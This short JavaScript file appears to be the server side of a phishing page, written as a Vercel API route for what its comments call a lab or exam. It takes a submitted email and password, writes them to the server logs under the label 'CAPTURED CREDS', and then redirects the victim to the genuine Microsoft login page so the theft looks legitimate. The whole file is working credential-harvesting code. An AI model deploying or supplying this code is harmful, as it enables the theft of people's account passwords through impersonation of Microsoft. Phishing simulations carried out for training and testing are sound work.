export default function handler(req, res) {
    if (req.method === 'POST') {
        const { email, password } = req.body;
        
        // In a real lab, you'd send this to a database. 
        // For the exam, we log it to the Vercel Server Logs.
        console.log(`CAPTURED CREDS: User: ${email} | Pass: ${password}`);

        // Redirect to real Microsoft to look legitimate
        res.redirect(302, 'https://login.microsoftonline.com');
    } else {
        res.status(405).send('Method Not Allowed');
    }
}
